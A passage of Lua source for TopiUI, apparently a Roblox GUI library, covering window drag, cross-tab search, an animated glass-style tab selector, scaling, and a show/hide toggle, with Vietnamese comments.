				{ ap.X, ap.Y, as.X, t },
				{ ap.X, ap.Y + as.Y - t, as.X, t },
				{ ap.X, ap.Y + t, t, as.Y - 2 * t },
				{ ap.X + as.X - t, ap.Y + t, t, as.Y - 2 * t },
			}
		end,
	})
	Connect(UIS.InputBegan, function(i)
		if not IsPress(i) or not Main.Visible then return end
		local p = PointerGui(i)
		local ap, as = Main.AbsolutePosition, Main.AbsoluteSize
		if p.X >= ap.X and p.X <= ap.X + as.X and p.Y >= ap.Y and p.Y <= ap.Y + as.Y then
			touching = true
			Window._interact = true
			BorderSet(true)
		end
	end)
	Connect(UIS.InputEnded, function(i)
		if not touching or not IsPress(i) then return end
		touching = false
		Delay(0.3, function()
			if not touching then
				Window._interact = false
				BorderSet(false)
			end
		end)
	end)

	----------------------------------------------------------------
	-- Title bar (tieu de + phu de xep doc nhu anh)
	----------------------------------------------------------------
	local TitleBar = Create("Frame", {
		Parent = Main, Size = UDim2.new(1, 0, 0, TITLE_H), BackgroundTransparency = 1, Active = true,
	})
	local titleHolder = Create("Frame", {
		Parent = TitleBar, Position = UDim2.fromOffset(16, 0), Size = UDim2.new(0, 220, 1, 0), BackgroundTransparency = 1,
	}, { Create("UIListLayout", {
		FillDirection = Enum.FillDirection.Vertical, VerticalAlignment = Enum.VerticalAlignment.Center,
		Padding = UDim.new(0, 1), SortOrder = Enum.SortOrder.LayoutOrder,
	}) })
	NewLabel(titleHolder, cfg.Title or "Title", 14, Enum.FontWeight.SemiBold, Theme.Text, 0, {
		AutomaticSize = Enum.AutomaticSize.XY, Size = UDim2.new(), TextWrapped = false, LayoutOrder = 1,
	})
	if cfg.SubTitle and cfg.SubTitle ~= "" then
		NewLabel(titleHolder, cfg.SubTitle, 11, Enum.FontWeight.Regular, Theme.Text, 0.4, {
			AutomaticSize = Enum.AutomaticSize.XY, Size = UDim2.new(), TextWrapped = false, LayoutOrder = 2,
		})
	end
	Create("Frame", {
		Parent = Main, Position = UDim2.fromOffset(0, TITLE_H), Size = UDim2.new(1, 0, 0, 1),
		BackgroundColor3 = Theme.TitleBarLine, BackgroundTransparency = 0.5, BorderSizePixel = 0,
	})

	local controls = Create("Frame", {
		Parent = TitleBar, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -8, 0.5, 0), Size = UDim2.fromOffset(150, 34),
		BackgroundTransparency = 1,
	}, { Create("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal, HorizontalAlignment = Enum.HorizontalAlignment.Right,
		VerticalAlignment = Enum.VerticalAlignment.Center, Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder,
	}) })
	local function ControlButton(order, round)
		local b = Create("TextButton", {
			Parent = controls, Size = UDim2.fromOffset(round and 30 or 34, round and 30 or 34),
			BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = round and 0.94 or 1,
			Text = "", AutoButtonColor = false, LayoutOrder = order, BorderSizePixel = 0,
		}, { round and Round() or Corner(7) })
		if round then Stroke(Theme.ElementBorder, 1, 0.4).Parent = b end
		local base = round and 0.94 or 1
		Connect(b.MouseEnter, function() Tween(b, 0.1, { BackgroundTransparency = 0.88 }) end)
		Connect(b.MouseLeave, function() Tween(b, 0.1, { BackgroundTransparency = base }) end)
		return b
	end
	-- nut tim kiem: cung kieu + animation voi cac nut kinh (giu = phong to + thau kinh, nha = bung ve + tia sang)
	local searchBtn = LiquidBox(controls, 30, 30, "", 0)
	searchBtn.LayoutOrder = 0
	local minBtn, maxBtn, closeBtn = ControlButton(1), ControlButton(2), ControlButton(3)

	DrawSearch(searchBtn, Theme.Text)
	Create("Frame", {
		Parent = minBtn, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(10, 1), BackgroundColor3 = Theme.Text, BorderSizePixel = 0,
	})
	local maxIcon = Create("Frame", {
		Parent = maxBtn, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
	})
	DrawMaximize(maxIcon, 10, Theme.Text)
	DrawX(closeBtn, 14, Theme.Text)

	-- Search box (mo ra khi bam nut kinh lup)
	local sWhite = Color3.new(1, 1, 1)
	local searchBox = Create("Frame", {
		Parent = TitleBar, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -166, 0.5, 0),
		Size = UDim2.fromOffset(0, 30), BackgroundColor3 = sWhite, BackgroundTransparency = 0.9,
		BorderSizePixel = 0, ClipsDescendants = true, Visible = false,
	}, { Round(), Stroke(sWhite, 1, 0.8) })
	local searchStroke = searchBox:FindFirstChildOfClass("UIStroke")
	local searchScale = Create("UIScale", { Parent = searchBox, Scale = 1 })
	local searchFX = LensFX(searchBox, UDim.new(1, 0))
	-- kinh lup nho ben trai o tim kiem
	local sIcon = Create("Frame", {
		Parent = searchBox, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(16, 15),
		Size = UDim2.fromOffset(16, 16), BackgroundTransparency = 1,
	})
	Create("Frame", {
		Parent = sIcon, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, -1.5, 0.5, -1.5),
		Size = UDim2.fromOffset(8, 8), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, { Round(), Stroke(Theme.Text, 1.2, 0.35) })
	Create("Frame", {
		Parent = sIcon, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 3.5, 0.5, 3.5),
		Size = UDim2.fromOffset(5, 1.2), Rotation = 45, BackgroundColor3 = Theme.Text, BackgroundTransparency = 0.35,
		BorderSizePixel = 0,
	})
	local searchTB = Create("TextBox", {
		Parent = searchBox, Position = UDim2.fromOffset(32, 0), Size = UDim2.new(1, -44, 1, 0), BackgroundTransparency = 1,
		ClearTextOnFocus = false, Text = "", PlaceholderText = "Search...", PlaceholderColor3 = Color3.fromRGB(170, 170, 182),
		TextColor3 = Theme.Text, TextSize = 12, FontFace = GetFont(), TextXAlignment = Enum.TextXAlignment.Left,
		ClipsDescendants = true,
	})
	-- focus: nen sang + vien day + nay nhe (giong o Input)
	Connect(searchTB.Focused, function()
		Tween(searchBox, 0.2, { BackgroundTransparency = 0.82 })
		Tween(searchStroke, 0.2, { Transparency = 0.35, Thickness = 1.5 })
		TweenS(searchScale, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.04 })
		searchFX:Set(0.7)
	end)
	Connect(searchTB.FocusLost, function()
		Tween(searchBox, 0.2, { BackgroundTransparency = 0.9 })
		Tween(searchStroke, 0.2, { Transparency = 0.8, Thickness = 1 })
		TweenS(searchScale, 0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Scale = 1 })
		searchFX:Set(0)
	end)
	-- Tim kiem xuyen tab: nhac cac element khop ra trang "ket qua", xoa o tim kiem thi tra ve dung cho cu
	local ResultsPage, EmptyLbl, TabDisplayRef = nil, nil, nil
	local ResultsHeaders = {}
	Window._searching = false

	local function ApplySearch(q)
		q = string.lower(q or "")
		local searching = q ~= ""
		Window._searching = searching
		if not ResultsPage then return end

		if not searching then
			for _, r in ipairs(Registry) do
				local el = r.el
				if el and el.Parent == ResultsPage then
					el.LayoutOrder = r.order
					el.Parent = r.parent
				end
			end
			for _, h in pairs(ResultsHeaders) do h.Visible = false end
			EmptyLbl.Visible = false
			ResultsPage.Visible = false
			local sel = Window.Tabs[Window.Selected]
			if sel then
				sel.Page.Visible = true
				TabDisplayRef.Text = sel.Title
			end
			return
		end

		for _, t in pairs(Window.Tabs) do t.Page.Visible = false end
		ResultsPage.Visible = true
		TabDisplayRef.Text = "Search"

		local tabHas, any = {}, false
		for _, r in ipairs(Registry) do
			local el = r.el
			if el and r.parent and r.parent.Parent and r.parent:IsDescendantOf(Main) then
				local hit = string.find(string.lower(r.title), q, 1, true) ~= nil
					or string.find(string.lower(r.desc), q, 1, true) ~= nil
				if hit then
					if el.Parent ~= ResultsPage then el.Parent = ResultsPage end
					el.LayoutOrder = r.tabIdx * 100000 + r.idx
					el.Visible = true
					any = true
					if r.tabTitle ~= "" then tabHas[r.tabIdx] = r.tabTitle end
				elseif el.Parent == ResultsPage then
					el.LayoutOrder = r.order
					el.Parent = r.parent
				end
			end
		end
		for idx, title in pairs(tabHas) do
			local h = ResultsHeaders[idx]
			if not h then
				h = NewLabel(ResultsPage, title, 12, Enum.FontWeight.SemiBold, Theme.SubText, 0, { LayoutOrder = idx * 100000 })
				ResultsHeaders[idx] = h
			end
			h.Visible = true
		end
		for idx, h in pairs(ResultsHeaders) do
			if not tabHas[idx] then h.Visible = false end
		end
		EmptyLbl.Visible = not any
	end
	local searchOpen = false
	Connect(searchBtn.MouseButton1Click, function()
		searchOpen = not searchOpen
		if searchOpen then
			searchBox.Visible = true
			TweenS(searchBox, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(190, 30) })
			task.delay(0.15, function() if searchOpen then searchTB:CaptureFocus() end end)
		else
			searchTB.Text = ""
			ApplySearch("")
			local tw = TweenS(searchBox, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.In, { Size = UDim2.fromOffset(0, 30) })
			On(tw.Completed, function()
				if not searchOpen then searchBox.Visible = false end
			end)
		end
	end)
	Connect(searchTB:GetPropertyChangedSignal("Text"), function() ApplySearch(searchTB.Text) end)

	-- Drag logic
	local dragging, dragStart, startPos
	local grabbing = false -- dang giu chuot (ke ca luc animation thu nho con chay)

	local function OverControls(pos)
		for _, f in ipairs({ controls, searchBox }) do
			if f.Visible then
				local a, sz = f.AbsolutePosition, f.AbsoluteSize
				if pos.X >= a.X and pos.X <= a.X + sz.X and pos.Y >= a.Y and pos.Y <= a.Y + sz.Y then
					return true
				end
			end
		end
		return false
	end

	Connect(TitleBar.InputBegan, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			Window._pointer = i.Position
			if Window.Max then
				if OverControls(i.Position) then return end
				-- dang full size: thu nho ve kich thuoc cu NGAY TRONG KHI bam vao con tro, roi tiep tuc keo
				grabbing = true
				Window:RestoreForDrag(i.Position, function()
					if grabbing and Window._pointer then
						dragging = true
						dragStart = Window._pointer
						startPos = Main.Position
					end
				end)
			else
				dragging, dragStart, startPos = true, i.Position, Main.Position
			end
		end
	end)
	Connect(UIS.InputChanged, function(i)
		if i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch then
			Window._pointer = i.Position
			if dragging then
				local d = i.Position - dragStart
				Main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
			end
		end
	end)
	Connect(UIS.InputEnded, function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			dragging = false
			grabbing = false
		end
	end)

	----------------------------------------------------------------
	-- Sidebar: tabs
	----------------------------------------------------------------
	local TabArea = Create("Frame", {
		Parent = Main, Position = UDim2.fromOffset(12 - 8, TITLE_H + 12 - 14), Size = UDim2.new(0, tabWidth + 16, 1, -(TITLE_H + 24) + 28),
		BackgroundTransparency = 1, ClipsDescendants = true,
	})
	-- TabArea rong hon vung tab (le 8 ngang / 14 doc) de vung kinh chon tab luc gian ra khong bi cat o mep
	local TabScroll = Create("ScrollingFrame", {
		Parent = TabArea, Position = UDim2.fromOffset(8, 14), Size = UDim2.new(1, -16, 1, -28), BackgroundTransparency = 1, BorderSizePixel = 0,
		ScrollBarThickness = 0, CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingLeft = UDim.new(0, 6), PaddingRight = UDim.new(0, 2),
			PaddingTop = UDim.new(0, 2), PaddingBottom = UDim.new(0, 2),
		}),
	})
	-- Selector: Off (do hoa thap nhat) = thanh xanh doc goc; Low/Medium/High = VUNG KINH MO chay toi tab da chon
	-- (khi chay gian ra thanh kinh long + sang vien, toi noi thi thu ve nay nhe, nhu thanh cong cu iOS)
	local Selector = Create("Frame", {
		Parent = TabArea, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.fromOffset(0, 19), Size = UDim2.fromOffset(3, 16),
		BackgroundColor3 = Theme.Accent, BorderSizePixel = 0, ZIndex = 2,
	}, { Corner(2) })
	local SelCorner = Selector:FindFirstChildOfClass("UICorner")
	local SelStroke = Stroke(Color3.new(1, 1, 1), 1, 1)
	SelStroke.Parent = Selector
	local SelGrad = Create("UIGradient", {
		Parent = Selector, Enabled = false,
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 0.45), NumberSequenceKeypoint.new(0.5, 0), NumberSequenceKeypoint.new(1, 0.45),
		}),
	})
	local SelFX = LensFX(Selector, UDim.new(0, 12))
	local selTween, selSize, selBusy
	local selToken = 0
	local lastSel
	local selLens = false         -- kinh dang bay / duoc giu: bop meo the gioi phia sau
	local drag = { on = false }
	local function GlassSel() return Library.TierId >= 1 end
	Library:_LensRegister(Selector, { On = function() return selLens end })

	-- Selector nam ngoai TabScroll nen lay vi tri THAT cua nut tab (AbsolutePosition),
	-- chia cho UIScale. Dung duoc khi cuon, doi scale, tab cao khac nhau, keo cua so.
	local function SelectorGoal(i)
		local t = Window.Tabs[i]
		if not t or not t.Button or not t.Button.Parent then return UDim2.fromOffset(0, 19), nil end
		local sc = uiScale.Scale
		if sc <= 0 then sc = 1 end
		local ap = t.Button.AbsolutePosition - TabArea.AbsolutePosition
		local as = t.Button.AbsoluteSize
		local cx, cy, w, h = (ap.X + as.X / 2) / sc, (ap.Y + as.Y / 2) / sc, as.X / sc, as.Y / sc
		if GlassSel() then
			return UDim2.fromOffset(cx, cy), UDim2.fromOffset(w, h)
		end
		return UDim2.fromOffset(0, cy), UDim2.fromOffset(3, 16)
	end

	-- tab gan nhat voi toa do y (don vi UIScale, trong TabArea)
	local function TabAtY(y)
		local best, bd
		for i in pairs(Window.Tabs) do
			local pos = SelectorGoal(i)
			local d = math.abs(pos.Y.Offset - y)
			if not bd or d < bd then best, bd = i, d end
		end
		return best
	end
	-- chu cua tab dang nam duoi kinh duoc phong to (nhu thau kinh)
	local function Magnify(idx)
		for i, t in pairs(Window.Tabs) do
			if t.LabelScale then
				TweenS(t.LabelScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = (i == idx) and 1.14 or 1 })
			end
		end
	end

	local function ApplySelectorLook()
		local g = GlassSel()
		if g then
			Selector.AnchorPoint = Vector2.new(0.5, 0.5)
			Selector.BackgroundColor3 = Color3.new(1, 1, 1)
			Selector.BackgroundTransparency = 0.8
			SelCorner.CornerRadius = UDim.new(0, 12)
			SelStroke.Transparency = 0.72
			SelStroke.Thickness = 1
			SelGrad.Enabled = true
		else
			Selector.AnchorPoint = Vector2.new(0, 0.5)
			Selector.BackgroundColor3 = Theme.Accent
			Selector.BackgroundTransparency = 0
			SelCorner.CornerRadius = UDim.new(0, 2)
			SelStroke.Transparency = 1
			SelGrad.Enabled = false
		end
		Selector.Active = g
		SelFX:Set(0, true)
		selLens = false
		drag.on = false
		if selTween then selTween:Cancel() selTween = nil end
		if selSize then selSize:Cancel() selSize = nil end
		selToken += 1
		selBusy = false
		lastSel = nil
		local cur = Window.Selected and Window.Tabs[Window.Selected]
		if cur then
			-- kinh da la "nen" cua tab chon, nen nut tab khong can nen rieng
			cur.Button.BackgroundTransparency = g and 1 or 0.89
			cur.Stroke.Transparency = g and 1 or 0.5
			local pos, size = SelectorGoal(Window.Selected)
			Selector.Position = pos
			if size then Selector.Size = size end
		else
			Selector.Size = g and UDim2.fromOffset(100, 34) or UDim2.fromOffset(3, 16)
		end
	end
	table.insert(Library._Appliers, ApplySelectorLook)

	-- Moi frame: neu khong dang tween / keo thi bam sat tab da chon (bat ca cuon touch/quan tinh,
	-- layout doi, tab moi them).
	Connect(RunService.RenderStepped, function()
		if not Window.Selected then return end
		if selBusy then
			lastSel = nil
			return
		end
		local pos, size = SelectorGoal(Window.Selected)
		local key = tostring(pos) .. (size and tostring(size) or "")
		if key ~= lastSel then
			lastSel = key
			Selector.Position = pos
			if size then Selector.Size = size end
		end
	end)

	-- GIU vung kinh dang dung o tab roi KEO toi tab muon chon (tha ra o tab nao thi chon tab do)
	local function EndDrag()
		if not drag.on then return end
		drag.on = false
		Magnify(nil)
		selLens = false
		local idx = TabAtY(Selector.Position.Y.Offset)
		if idx and idx ~= Window.Selected then
			Window:SelectTab(idx)
		elseif Window.Selected then
			-- tha ve cho cu
			selToken += 1
			local my = selToken
			selBusy = true
			local pos, size = SelectorGoal(Window.Selected)
			selTween = TweenS(Selector, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Position = pos })
			if size then
				selSize = TweenS(Selector, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
					Size = size, BackgroundTransparency = 0.8,
				})
			end
			SelFX:Set(0)
			Delay(0.4, function() if selToken == my and not drag.on then selBusy = false end end)
		end
	end
	Connect(Selector.InputBegan, function(i)
		if not GlassSel() or not Window.Selected or not IsPress(i) then return end
		local _, size = SelectorGoal(Window.Selected)
		if not size then return end
		drag.on = true
		drag.hover = Window.Selected
		local py = (PointerGui(i).Y - TabArea.AbsolutePosition.Y) / uiScale.Scale
		drag.off = py - Selector.Position.Y.Offset -- lech giua diem cham va tam kinh
		selToken += 1
		if selTween then selTween:Cancel() selTween = nil end
		if selSize then selSize:Cancel() selSize = nil end
		selBusy = true
		selLens = true
		selSize = TweenS(Selector, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(size.X.Offset + 10, size.Y.Offset + 10), BackgroundTransparency = 0.88,
		})
		SelFX:Set(1)
	end)
	Connect(UIS.InputChanged, function(i)
		if not drag.on then return end
		if i.UserInputType ~= Enum.UserInputType.MouseMovement and i.UserInputType ~= Enum.UserInputType.Touch then return end
		local py = (PointerGui(i).Y - TabArea.AbsolutePosition.Y) / uiScale.Scale - drag.off
		local lo, hi
		for idx in pairs(Window.Tabs) do
			local y = SelectorGoal(idx).Y.Offset
			lo = lo and math.min(lo, y) or y
			hi = hi and math.max(hi, y) or y
		end
		if not lo then return end
		py = math.clamp(py, lo, hi)
		Selector.Position = UDim2.fromOffset(Selector.Position.X.Offset, py)
		local idx = TabAtY(py)
		if idx ~= drag.hover then
			drag.hover = idx
			Magnify(idx)
		end
	end)
	Connect(UIS.InputEnded, function(i)
		if drag.on and IsPress(i) then EndDrag() end
	end)
	ApplySelectorLook()

	local TabDisplay = NewLabel(Main, "", 28, Enum.FontWeight.SemiBold, Theme.Text, 0, {
		Position = UDim2.fromOffset(tabWidth + 28, TITLE_H + 12), Size = UDim2.new(1, -(tabWidth + 40), 0, 34),
		AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
	})
	local ContainerHolder = Create("Frame", {
		Parent = Main, Position = UDim2.fromOffset(tabWidth + 26, TITLE_H + 56), Size = UDim2.new(1, -(tabWidth + 38), 1, -(TITLE_H + 68)),
		BackgroundTransparency = 1, ClipsDescendants = true,
	})

	TabDisplayRef = TabDisplay
	ResultsPage = Create("ScrollingFrame", {
		Name = "SearchResults", Parent = ContainerHolder, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
		ScrollBarThickness = 3, ScrollBarImageColor3 = Color3.new(1, 1, 1), ScrollBarImageTransparency = 0.95,
		CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y, Visible = false,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingLeft = UDim.new(0, 2), PaddingTop = UDim.new(0, 2),
			PaddingRight = UDim.new(0, 8), PaddingBottom = UDim.new(0, 4),
		}),
	})
	EmptyLbl = NewLabel(ResultsPage, "No results", 13, Enum.FontWeight.Regular, Theme.SubText, 0, {
		LayoutOrder = 2000000000, Visible = false,
	})

	function Window:SelectTab(i)
		local target = self.Tabs[i]
		if not target then return end
		self.Selected = i
		for idx, t in pairs(self.Tabs) do
			local sel = idx == i
			Tween(t.Button, 0.15, { BackgroundTransparency = sel and (GlassSel() and 1 or 0.89) or 1 })
			Tween(t.Label, 0.15, { TextTransparency = sel and 0 or 0.4 })
			Tween(t.Stroke, 0.15, { Transparency = sel and (GlassSel() and 1 or 0.5) or 1 })
			if t.Icon then Tween(t.Icon, 0.15, { ImageTransparency = sel and 0 or 0.4 }) end
			t.Page.Visible = sel and not self._searching
		end
		selToken += 1
		local my = selToken
		drag.on = false
		if selTween then selTween:Cancel() selTween = nil end
		if selSize then selSize:Cancel() selSize = nil end
		selBusy = false
		-- layout chua tinh xong (tab vua them) thi bo tween, vong lap RenderStepped se tu snap vao dung cho
		if target.Button.AbsoluteSize.Y > 0 then
			local pos, size = SelectorGoal(i)
			if not GlassSel() or not size then
				-- thanh xanh goc (do hoa thap nhat: Tween se gan thang, khong hoat anh)
				selTween = TweenS(Selector, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Position = pos })
				if not Library.AnimOff then
					selBusy = true
					Delay(0.35, function() if selToken == my then selBusy = false end end)
				end
			else
				selBusy = true
				selLens = true
				local dist = math.abs(pos.Y.Offset - Selector.Position.Y.Offset)
				local stretch = math.clamp(dist * 0.4, 6, 24)
				selTween = TweenS(Selector, 0.34, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Position = pos })
				-- giai doan 1: vung kinh gian ra thanh kinh long + sang vien luc dang chay
				selSize = TweenS(Selector, 0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, {
					Size = UDim2.fromOffset(size.X.Offset + 4, size.Y.Offset + stretch), BackgroundTransparency = 0.9,
				})
				SelFX:Set(1)
				-- giai doan 2: toi noi thi thu ve vung kinh nghi, nay nhe
				Delay(0.14, function()
					if selToken ~= my then return end
					local _, rs = SelectorGoal(i)
					selSize = TweenS(Selector, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
						Size = rs or size, BackgroundTransparency = 0.8,
					})
					SelFX:Set(0)
				end)
				Delay(0.55, function() if selToken == my then selBusy = false selLens = false end end)
			end
		end

if not self._searching then TabDisplay.Text = target.Title end
		TabDisplay.TextTransparency = 1
		Tween(TabDisplay, 0.3, { TextTransparency = 0 })
		target.Page.Position = UDim2.fromOffset(0, 14)
		Tween(target.Page, 0.25, { Position = UDim2.fromOffset(0, 0) })
	end

	function Window:AddTab(tcfg)
		if self._ck ~= CR_H then error("TopiUI: integrity check failed", 0) end
		tcfg = tcfg or {}
		self.TabCount += 1
		local index = self.TabCount
		local tab = { Title = tcfg.Title or "Tab", Index = index }
		tab.Button = Create("TextButton", {
			Parent = TabScroll, Size = UDim2.new(1, 0, 0, 34), BackgroundColor3 = Color3.new(1, 1, 1),
			BackgroundTransparency = 1, Text = "", AutoButtonColor = false, LayoutOrder = index, BorderSizePixel = 0,
		}, { Corner(6) })
		tab.Stroke = Stroke(Theme.ElementBorder, 1, 1)
		tab.Stroke.Parent = tab.Button
		local offset = 14
		local icon = tcfg.Icon
		if icon and icon ~= "" then
			if tonumber(icon) then icon = "rbxassetid://" .. icon end
			tab.Icon = Create("ImageLabel", {
				Parent = tab.Button, BackgroundTransparency = 1, AnchorPoint = Vector2.new(0, 0.5),
				Position = UDim2.new(0, 12, 0.5, 0), Size = UDim2.fromOffset(16, 16), Image = icon,
				ImageColor3 = Theme.Accent, ImageTransparency = 0.4,
			})
			offset = 38
		end
		tab.Label = NewLabel(tab.Button, tab.Title, 12, Enum.FontWeight.Medium, Theme.Text, 0.4, {
			AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, offset, 0.5, 0), Size = UDim2.new(1, -(offset + 6), 1, 0),
			AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
		})
		Connect(tab.Button.MouseEnter, function()
			if Window.Selected ~= index then Tween(tab.Button, 0.1, { BackgroundTransparency = 0.95 }) end
		end)
		Connect(tab.Button.MouseLeave, function()
			if Window.Selected ~= index then Tween(tab.Button, 0.1, { BackgroundTransparency = 1 }) end
		end)
		tab.LabelScale = Create("UIScale", { Parent = tab.Label, Scale = 1 })
		Connect(tab.Button.MouseButton1Down, function()
			if GlassSel() then
				TweenS(tab.LabelScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.14 })
			end
		end)
		Connect(tab.Button.MouseLeave, function()
			if not drag.on then
				TweenS(tab.LabelScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
			end
		end)
		Connect(tab.Button.MouseButton1Click, function()
			TweenS(tab.LabelScale, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
			-- dang tim kiem thi bam tab = thoat ket qua, mo tab do
			if Window._searching then searchTB.Text = "" end
			Window:SelectTab(index)
		end)

		tab.Page = Create("ScrollingFrame", {
			Parent = ContainerHolder, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
			ScrollBarThickness = 3, ScrollBarImageColor3 = Color3.new(1, 1, 1), ScrollBarImageTransparency = 0.95,
			CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y, Visible = false,
		}, {
			Create("UIListLayout", { Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder }),
			Create("UIPadding", {
				PaddingLeft = UDim.new(0, 2), PaddingTop = UDim.new(0, 2),
				PaddingRight = UDim.new(0, 8), PaddingBottom = UDim.new(0, 4),
			}),
		})
		tab.Page:SetAttribute("TabTitle", tab.Title)
		tab.Page:SetAttribute("TabIndex", index)
		tab.Container = tab.Page
		self.Tabs[index] = tab
		if index == 1 then self:SelectTab(1) end
		return setmetatable(tab, { __index = Elements })
	end

	-- Doi scale ca UI (1 = 580x460 goc). Giu nguyen tam UI.
	function Window:SetScale(n)
		n = math.clamp(tonumber(n) or 1, 0.3, 3)
		uiScale.Scale = n
		Library._uiScale = n
	end

	-- Dat lai kich thuoc HIEN THI, thu nho/phong to ca UI theo ti le (giong cfg.Size luc tao)
	function Window:SetSize(udim)
		local ga = gui.AbsoluteSize
		local w = udim.X.Scale * ga.X + udim.X.Offset
		local h = udim.Y.Scale * ga.Y + udim.Y.Offset
		local sc = math.clamp(math.min(w / BASE_W, h / BASE_H), 0.3, 3)
		uiScale.Scale = sc
		Library._uiScale = sc
		local logical = UDim2.fromOffset(w / sc, h / sc)
		Main.Size = logical
		if not self.Max then self._savedSize = logical end
	end

	function Window:SetTransparency(n)
		Window._transparency = n
		Window:_ApplyGlass()
	end

	Window.MinimizeKey = minimizeKey

	local function KeyName(k)
		return typeof(k) == "EnumItem" and k.Name or tostring(k)
	end

	----------------------------------------------------------------
	-- Nut toggle an/hien UI
	----------------------------------------------------------------
	local TOGGLE_IMAGE = cfg.ToggleImage or "rbxassetid://77671524243147"
	local TOGGLE_SIZE = cfg.ToggleSize or 50
	local SHOWN_RATIO = 0.95
	local HIDDEN_RATIO = 0.75

	local toggle = Create("TextButton", {
		Name = "TopiToggle", Parent = gui,
		Position = cfg.TTogglePosition or UDim2.fromOffset(20, 250),
		Size = UDim2.fromOffset(TOGGLE_SIZE, TOGGLE_SIZE),
		BackgroundColor3 = Color3.fromRGB(45, 45, 45), BackgroundTransparency = 0.2,
		Text = "", AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 100,
	}, {
		Create("UICorner", { CornerRadius = UDim.new(1, 0) }),
		Stroke(Theme.AcrylicBorder, 1, 0.3),
	})
	local toggleScale = Create("UIScale", { Parent = toggle, Scale = 1 })
	local logo = Create("ImageLabel", {
		Parent = toggle, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(TOGGLE_SIZE * SHOWN_RATIO, TOGGLE_SIZE * SHOWN_RATIO),
		BackgroundTransparency = 1, Image = TOGGLE_IMAGE, ZIndex = 101,
	}, { Create("UICorner", { CornerRadius = UDim.new(1, 0) }) })

	local function UpdateToggle(visible)
		local ratio = visible and SHOWN_RATIO or HIDDEN_RATIO
		Tween(logo, 0.2, { Size = UDim2.fromOffset(TOGGLE_SIZE * ratio, TOGGLE_SIZE * ratio) })
		Tween(toggle, 0.2, {
			BackgroundColor3 = visible and Color3.fromRGB(45, 45, 45) or Color3.new(1, 1, 1),
			BackgroundTransparency = visible and 0.2 or 0,
		})
	end
	UpdateToggle(true)

	-- hover / nhan: nut nay nhu giot nuoc
	Connect(toggle.MouseEnter, function()
		TweenS(toggleScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.07 })
	end)
	Connect(toggle.MouseLeave, function()
		TweenS(toggleScale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
	end)

	local flow = FlowAnim.new(Window, toggle, toggleScale)
	Window._flow = flow

	function Window:SetVisible(v)
		-- chi chan luc intro / dang thoat; Hide/Show dang chay thi van cho nhan de len
		if flow.Locked or Library._exiting then return end
		self.Minimized = not v
		if v then
			UpdateToggle(true)
			flow:Show()
		else
			UpdateToggle(false)
			flow:Hide()
		end
		if v == false and self._hinted ~= true then
			self._hinted = true
			Library:Notify({
				Title = "TopiUI",
				Content = "Nhấn " .. KeyName(self.MinimizeKey) .. " hoặc bấm logo để ẩn/hiện UI.",
				Duration = 5,
			})
		end
	end

	function Window:Minimize()
		self:SetVisible(self.Minimized)
	end

	-- HIEU UNG THOAT: UI thu nho ve tam, toggle bi keo ve tam, roi "pum" no tung ra tu tam, mo dan, xoa UI
	function Window:PlayExit(onDone)
		if Library.AnimOff then
